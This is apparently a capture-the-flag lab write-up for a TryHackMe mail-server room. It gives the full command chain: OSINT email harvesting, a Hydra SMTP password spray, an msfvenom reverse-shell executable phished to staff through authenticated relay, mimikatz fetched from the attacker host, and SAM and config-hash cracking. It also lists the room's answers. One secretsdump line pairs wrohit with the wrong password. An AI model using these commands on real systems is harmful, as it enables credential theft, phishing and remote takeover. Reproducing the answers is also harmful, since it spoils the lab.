# **You Got Mail**

Room: https://tryhackme.com/room/yougotmail

Author: `xG//05t`  
Date: December 3, 2026

> **Disclaimer:** This document is for educational purposes only. All activity was performed against an authorized lab target as part of a sanctioned security assessment. The in-scope boundary was active testing on `10.64.190.53` and passive reconnaissance only on `brownbrick.co`.

> **Note:** The target host is a standalone Windows Server 2019 box named `BRICK-MAIL` running `hMailServer`. The engagement name reflects the attack path: recon feeds a phishing campaign that lands code execution through the mail service.

# **Summary**

Passive review of `brownbrick.co` produced the full team email roster and a site-derived password wordlist. An active scan of `10.64.190.53` exposed `hMailServer` across SMTP, POP3, and IMAP alongside SMB, WinRM, and RDP. An SMTP credential spray recovered a valid mailbox login for `lhedvig`. That mailbox login allowed authenticated relay through the company mail server, which was used to deliver a reverse shell executable to the rest of the team. Execution returned a session as `BRICK-MAIL\wrohit`, a local administrator. From that session the user flag was read from disk, the local SAM was dumped to recover and crack `wrohit` password, and the `hMailServer` configuration file yielded the administrator dashboard hash.

Answers, in question order:

- Q1 user flag: `THM{l1v1n_7h3_br1ck_l1f3}`
- Q2 `wrohit` password: `superstar`
- Q3 `hMailServer` administrator dashboard password: `password`

# **Attack Chain**

```
Passive recon (brownbrick.co)
    |  team email roster + CeWL wordlist
    v
Port scan (10.64.190.53)
    |  hMailServer 25/110/143/587, SMB 445, WinRM 5985, RDP 3389
    v
Hydra SMTP spray
    |  lhedvig@brownbrick.co : bricks
    v
msfvenom EXE + sendemail relay (as lhedvig) + penelope listener
    |  reverse shell as BRICK-MAIL\wrohit (local admin, SeImpersonate)
    v
C:\Users\wrohit\Desktop\flag.txt ............ Q1  THM{l1v1n_7h3_br1ck_l1f3}
mimikatz lsadump::sam -> crack wrohit NTLM .... Q2  superstar
hMailServer.ini AdministratorPassword hash ... Q3  password
```

# **1. Passive Reconnaissance**

Browsed `brownbrick.co` as a normal visitor. The team page at `https://brownbrick.co/menu.html` listed six staff addresses. These were saved to `emails.txt`, one per line.

```
oaurelius@brownbrick.co
tchikondi@brownbrick.co
wrohit@brownbrick.co
pcathrine@brownbrick.co
lhedvig@brownbrick.co
fstamatis@brownbrick.co
```

# **2. Wordlist Generation**

Ran `cewl` against the in-scope domain to build a candidate password list from site content, then removed the tool banner line that redirection writes to the top of the file.

```
cewl --lowercase https://brownbrick.co/ > passwords.txt
sed -i '1d' passwords.txt
```

# **3. Active Enumeration**

Scanned the authorized target with `rustscan` piping into `nmap` for service and script detail.

```
rustscan -a 10.64.190.53 --ulimit 5000 -b 1500 -t 2000 -- -sC -sV -oN youGotMail.nmap
```

Key services:

- `25`, `587` `hMailServer smtpd` with `AUTH LOGIN` advertised
- `110` `hMailServer pop3d`
- `143` `hMailServer imapd`
- `445` SMB, `3389` RDP, `5985` WinRM
- Host `BRICK-MAIL`, Windows Server 2019 build 17763

The `AUTH LOGIN` support on SMTP confirmed the mail service would validate submitted credentials, which set up the spray.

# **4. Credential Spray**

Sprayed the six addresses against SMTP using the CeWL wordlist with `hydra`.

```
hydra -L emails.txt -P passwords.txt 10.64.190.53 smtp -o hydra_results.txt
```

Result:

```
[25][smtp] host: 10.64.190.53   login: lhedvig@brownbrick.co   password: bricks
```

Valid mailbox credential: `lhedvig@brownbrick.co` : `bricks`. The password `bricks` came straight from the site wordlist.

# **5. Phishing Payload Delivery and Foothold**

Built a reverse shell executable with `msfvenom`.

```
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<VPN_IP> LPORT=443 -f exe -o shell.exe
```

Started the `penelope` handler on the matching port.

```
sudo penelope -p 443
```

Used the recovered `lhedvig` mailbox credential to authenticate to the company SMTP service and relay the payload to the full team roster with `sendemail`.

```
for email in $(cat emails.txt); do sendemail -f "lhedvig@brownbrick.co" -t "$email" -u "test" -m "test" -a shell.exe -s 10.64.190.53:25 -xu "lhedvig@brownbrick.co" -xp "bricks"; done
```

A session returned to the handler as `BRICK-MAIL\wrohit`. `whoami /all` confirmed the account sits in `BUILTIN\Administrators` at High integrity with `SeImpersonatePrivilege` and `SeDebugPrivilege` enabled, so no privilege escalation step was needed for the remaining objectives.

# **6. Q1: User Flag**

Read the flag from the `wrohit` desktop.

```
type C:\Users\wrohit\Desktop\flag.txt
```

```
THM{l1v1n_7h3_br1ck_l1f3}
```

# **7. Q2: wrohit Password**

Dumped the local SAM on-box with `mimikatz`. The `token::elevate` call used the enabled `SeImpersonatePrivilege` to impersonate `SYSTEM` before `lsadump::sam`.

```
curl http://<VPN_IP>:8080/mimikatz.exe -o mimikatz.exe
.\mimikatz.exe "token::elevate" "lsadump::sam" "exit"
```

Remote equivalent for the same dump:

```
impacket-secretsdump BRICK-MAIL/wrohit:'bricks'@10.64.190.53
```

The five non-admin mail users all shared one NTLM hash `034c830cc313485a82e57a0d9dfa14e4`, meaning they were provisioned with the same password. `wrohit` carried a unique hash.

```
wrohit  NTLM: 8458995f1d0a4b0c107fb8e23362c814
```

Identified the hash as NTLM and resolved it through https://crackstation.net/.

```
8458995f1d0a4b0c107fb8e23362c814 : superstar
```

`wrohit` password: `superstar`

# **8. Q3: hMailServer Administrator Dashboard Password**

Read the `hMailServer` configuration file from the install directory.

```
type "C:\Program Files (x86)\hMailServer\Bin\hMailServer.ini"
```

The `[Security]` section held the administrator credential as an unsalted MD5 hash. The `[Database]` section carried a separate Blowfish-encrypted database connection password `47f104fa02185e821a83b2cfa56cf4ec` (`PasswordEncryption=1`), which is the backend connection secret and not the dashboard login.

```
AdministratorPassword=5f4dcc3b5aa765d61d8327deb882cf99
```

Identified the hash as unsalted MD5 and resolved it through https://crackstation.net/.

```
5f4dcc3b5aa765d61d8327deb882cf99 : password
```

`hMailServer` administrator dashboard password: `password`
